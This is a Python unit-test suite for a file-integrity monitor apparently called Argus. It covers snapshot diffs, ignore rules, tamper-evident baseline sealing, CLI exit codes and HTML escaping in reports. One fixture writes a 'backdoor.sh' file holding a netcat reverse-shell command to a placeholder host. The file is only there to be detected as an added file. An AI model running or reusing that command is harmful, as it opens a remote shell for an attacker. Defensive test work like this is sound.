import contextlib
import io
import json
import os
import shutil
import tempfile
import unittest
from pathlib import Path

from argus import cli
from argus.core import diff, is_ignored, snapshot
from argus.seal import SealBroken, load_baseline, load_key, save_baseline


class ArgusTestCase(unittest.TestCase):
    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="argus-test-"))
        self.root = self.tmp / "tree"
        self.root.mkdir()
        self._env = {k: os.environ.get(k) for k in ("ARGUS_HOME", "ARGUS_KEY", "NO_COLOR")}
        os.environ["ARGUS_HOME"] = str(self.tmp / "home")
        os.environ.pop("ARGUS_KEY", None)
        os.environ["NO_COLOR"] = "1"
        self.write("README.md", "hello\n")
        self.write("src/app.py", "print('hi')\n")
        self.write("src/config.yml", "debug: false\n")

    def tearDown(self):
        for k, v in self._env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write(self, rel, text):
        p = self.root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8")
        return p

    def run_cli(self, *argv):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = cli.main(list(argv))
        return code, out.getvalue(), err.getvalue()


class TestDiff(ArgusTestCase):
    def test_clean(self):
        a = snapshot(self.root)
        self.assertFalse(diff(a, snapshot(self.root)))

    def test_detects_add_modify_remove(self):
        a = snapshot(self.root)
        self.write("src/app.py", "print('pwned')\n")
        self.write("backdoor.sh", "nc -e /bin/sh evil 4444\n")
        (self.root / "README.md").unlink()
        c = diff(a, snapshot(self.root))
        self.assertEqual(c.modified, ["src/app.py"])
        self.assertEqual(c.added, ["backdoor.sh"])
        self.assertEqual(c.removed, ["README.md"])
        self.assertEqual(c.total, 3)

    def test_rename_is_detected(self):
        a = snapshot(self.root)
        (self.root / "src/config.yml").rename(self.root / "src/config.bak")
        c = diff(a, snapshot(self.root))
        self.assertEqual(c.renamed, [("src/config.yml", "src/config.bak")])
        self.assertEqual((c.added, c.removed), ([], []))

    @unittest.skipIf(os.name == "nt", "POSIX permission bits")
    def test_mode_change(self):
        a = snapshot(self.root)
        os.chmod(self.root / "src/app.py", 0o755)
        c = diff(a, snapshot(self.root))
        self.assertEqual([p for p, _, _ in c.mode_changed], ["src/app.py"])

    def test_ignores(self):
        self.write("node_modules/x/index.js", "x")
        self.write("deep/__pycache__/m.pyc", "x")
        snap = snapshot(self.root)
        self.assertNotIn("node_modules/x/index.js", snap)
        self.assertNotIn("deep/__pycache__/m.pyc", snap)
        self.assertTrue(is_ignored("a/b/.git/HEAD", [".git"]))
        self.assertTrue(is_ignored("logs/today.log", ["*.log"]))
        self.assertFalse(is_ignored("src/app.py", ["*.log"]))

    def test_anchored_ignores(self):
        self.assertTrue(is_ignored("proc", ["/proc"]))
        self.assertTrue(is_ignored("proc/1/status", ["/proc"]))
        self.assertFalse(is_ignored("usr/src/proc/x.c", ["/proc"]))
        self.assertTrue(is_ignored("var/lib/aide/aide.db", ["/var/lib/aide/"]))
        self.assertFalse(is_ignored("var/lib/aided", ["/var/lib/aide"]))
        self.write("proc/x", "x")
        self.write("srv/proc/y", "y")
        snap = snapshot(self.root, ["/proc"])
        self.assertNotIn("proc/x", snap)
        self.assertIn("srv/proc/y", snap)


class TestSeal(ArgusTestCase):
    def test_roundtrip(self):
        key = load_key(create=True)
        b = self.tmp / "b.json"
        save_baseline(b, self.root, snapshot(self.root), [], key)
        _, records = load_baseline(b, key)
        self.assertIn("src/app.py", records)

    def test_hermes_edit_is_caught(self):
        """An attacker rewrites the baseline hash to match their backdoor."""
        key = load_key(create=True)
        b = self.tmp / "b.json"
        save_baseline(b, self.root, snapshot(self.root), [], key)
        self.write("src/app.py", "print('pwned')\n")
        doc = json.loads(b.read_text())
        doc["files"]["src/app.py"]["sha256"] = snapshot(self.root)["src/app.py"].sha256
        b.write_text(json.dumps(doc))
        with self.assertRaises(SealBroken):
            load_baseline(b, key)

    def test_wrong_key_is_caught(self):
        b = self.tmp / "b.json"
        save_baseline(b, self.root, snapshot(self.root), [], b"k1")
        with self.assertRaises(SealBroken):
            load_baseline(b, b"k2")

    def test_env_key_wins(self):
        os.environ["ARGUS_KEY"] = "ci-secret"
        self.assertEqual(load_key(), b"ci-secret")


class TestCLI(ArgusTestCase):
    def test_full_flow_and_exit_codes(self):
        code, out, _ = self.run_cli("init", str(self.root))
        self.assertEqual(code, cli.EXIT_CLEAN)
        self.assertIn("sealed 3 files", out)

        code, out, _ = self.run_cli("scan", str(self.root))
        self.assertEqual(code, cli.EXIT_CLEAN)
        self.assertIn("no drift", out)

        self.write("src/app.py", "print('pwned')\n")
        code, out, _ = self.run_cli("scan", str(self.root), "--json")
        self.assertEqual(code, cli.EXIT_DRIFT)
        findings = json.loads(out)["findings"]
        self.assertEqual([(f["kind"], f["path"]) for f in findings], [("modified", "src/app.py")])

    def test_init_refuses_overwrite(self):
        self.run_cli("init", str(self.root))
        code, _, err = self.run_cli("init", str(self.root))
        self.assertEqual(code, cli.EXIT_ERROR)
        self.assertIn("--force", err)
        code, _, _ = self.run_cli("init", str(self.root), "--force")
        self.assertEqual(code, cli.EXIT_CLEAN)

    def test_tampered_baseline_exit_code(self):
        self.run_cli("init", str(self.root))
        b = self.root / ".argus" / "baseline.json"
        b.write_text(b.read_text().replace("README.md", "README.mx"))
        code, _, err = self.run_cli("scan", str(self.root))
        self.assertEqual(code, cli.EXIT_HERMES)
        self.assertIn("HERMES WAS HERE", err)

    def test_missing_baseline(self):
        code, _, err = self.run_cli("scan", str(self.root))
        self.assertEqual(code, cli.EXIT_ERROR)

    def test_peacock_report(self):
        self.run_cli("init", str(self.root))
        self.write("a&b.txt", "x")  # file names are attacker-controlled; they must be escaped
        report = self.tmp / "r.html"
        code, _, _ = self.run_cli("peacock", str(self.root), "-o", str(report))
        self.assertEqual(code, cli.EXIT_DRIFT)
        html = report.read_text(encoding="utf-8")
        self.assertIn("Argus drift report", html)
        self.assertIn("a&amp;b.txt", html)
        self.assertNotIn("a&b.txt", html)


if __name__ == "__main__":
    unittest.main()
